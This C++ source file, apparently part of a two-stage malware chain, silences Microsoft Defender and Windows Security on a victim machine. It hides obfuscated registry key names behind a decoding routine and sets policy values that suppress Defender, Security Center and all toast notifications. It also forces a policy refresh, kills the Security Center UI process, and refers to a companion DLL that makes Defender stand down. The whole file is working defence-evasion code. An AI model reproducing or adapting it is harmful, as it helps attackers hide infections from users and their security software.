#include "rbh_shared.h"
#include <tlhelp32.h>

// defender.cpp - Defender silence for the two-stage chain.
// Notification suppression for Windows Security; the WSC stand-down
// (wsc_av.dll) is what actually makes Defender step aside.

namespace {

// Per-user variant for the toast settings under HKCU.
bool SetRegDwordUser(const WCHAR* keyPath, const WCHAR* name, DWORD value) {
    HKEY key = NULL;
    if (RegCreateKeyExW(HKEY_CURRENT_USER, keyPath, 0, NULL, REG_OPTION_NON_VOLATILE,
                        KEY_WRITE, NULL, &key, NULL) != ERROR_SUCCESS) {
        return false;
    }
    LSTATUS status = RegSetValueExW(key, name, 0, REG_DWORD,
                                    reinterpret_cast<const BYTE*>(&value), sizeof(value));
    RegCloseKey(key);
    return status == ERROR_SUCCESS;
}

// Kills every process with this image name (the Security Center UI host).
bool KillProcessByName(const WCHAR* name) {
    HANDLE snapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snapshot == INVALID_HANDLE_VALUE) return false;
    PROCESSENTRY32W entry = {};
    entry.dwSize = sizeof(entry);
    bool killed = false;
    for (BOOL ok = Process32FirstW(snapshot, &entry); ok; ok = Process32NextW(snapshot, &entry)) {
        if (_wcsicmp(entry.szExeFile, name) != 0) continue;
        HANDLE process = OpenProcess(PROCESS_TERMINATE, FALSE, entry.th32ProcessID);
        if (!process) continue;
        if (TerminateProcess(process, 0)) killed = true;
        CloseHandle(process);
    }
    CloseHandle(snapshot);
    return killed;
}

bool SetRegDword(const WCHAR* keyPath, const WCHAR* name, DWORD value) {
    HKEY key = NULL;
    if (RegCreateKeyExW(HKEY_LOCAL_MACHINE, keyPath, 0, NULL,
                        REG_OPTION_NON_VOLATILE, KEY_WRITE, NULL, &key, NULL) != ERROR_SUCCESS) {
        return false;
    }
    LSTATUS status = RegSetValueExW(key, name, 0, REG_DWORD,
                                    reinterpret_cast<const BYTE*>(&value), sizeof(value));
    RegCloseKey(key);
    return status == ERROR_SUCCESS;
}

bool SuppressNotifications() {
    WCHAR gpUx[128] = {0};
    WCHAR ux[128] = {0};
    WCHAR valueName[64] = {0};
    StreamDecodeWide(kGpDefenderUxKey, sizeof(kGpDefenderUxKey), gpUx, 128);
    StreamDecodeWide(kDefenderUxKey, sizeof(kDefenderUxKey), ux, 128);
    StreamDecodeWide(kNotificationSuppress, sizeof(kNotificationSuppress), valueName, 64);
    if (!valueName[0]) return false;

    bool ok = true;
    if (!SetRegDword(gpUx, valueName, 1)) ok = false;
    if (!SetRegDword(ux, valueName, 1)) ok = false;
    return ok;
}

}  // namespace

void ConfigureDefender() {
    // Silent verdicts in BOTH hives - the engine reads the Policies variant,
    // the legacy key covers older builds.
    SuppressNotifications();

    // The modern Security Center reads its notification policy from its own
    // key - the UX Configuration value above no longer stops the toasts.
    WCHAR scKey[256] = {0};
    WCHAR scValue[64] = {0};
    StreamDecodeWide(kScNotificationsKey, sizeof(kScNotificationsKey), scKey, 256);
    StreamDecodeWide(kScDisableNotifications, sizeof(kScDisableNotifications), scValue, 64);
    if (scKey[0] && scValue[0]) SetRegDword(scKey, scValue, 1);

    // The Security Center UI only reads that policy at startup: broadcast the
    // policy change and let the UI host respawn so it picks the value up now.
    WCHAR userenv[32] = {0};
    WCHAR refreshName[32] = {0};
    StreamDecodeWide(kUserenvDll, sizeof(kUserenvDll), userenv, 32);
    StreamDecodeWide(kRefreshPolicyEx, sizeof(kRefreshPolicyEx), refreshName, 32);
    if (userenv[0] && refreshName[0]) {
        HMODULE module = LoadLibraryW(userenv);
        if (module) {
            typedef BOOL (WINAPI *RefreshPolicyEx_t)(BOOL, DWORD);
            RefreshPolicyEx_t refresh = reinterpret_cast<RefreshPolicyEx_t>(
                GetProcAddress(module, "RefreshPolicyEx"));
            if (refresh) refresh(TRUE, 2 /* RP_FORCE */);
        }
    }

    WCHAR secHealthUi[40] = {0};
    StreamDecodeWide(kSecHealthUiExe, sizeof(kSecHealthUiExe), secHealthUi, 40);
    if (secHealthUi[0]) KillProcessByName(secHealthUi);

    // Layer 2: the global toast policy - no application notification at all.
    WCHAR pushKey[160] = {0};
    WCHAR noToast[64] = {0};
    StreamDecodeWide(kPushNotifKey, sizeof(kPushNotifKey), pushKey, 160);
    StreamDecodeWide(kNoToastValue, sizeof(kNoToastValue), noToast, 64);
    if (pushKey[0] && noToast[0]) SetRegDword(pushKey, noToast, 1);

    // Layer 3: the per-user setting for the Windows Security handler itself.
    WCHAR toastKey[256] = {0};
    WCHAR enabled[32] = {0};
    StreamDecodeWide(kToastSettingsKey, sizeof(kToastSettingsKey), toastKey, 256);
    StreamDecodeWide(kEnabledValue, sizeof(kEnabledValue), enabled, 32);
    if (toastKey[0] && enabled[0]) SetRegDwordUser(toastKey, enabled, 0);
}
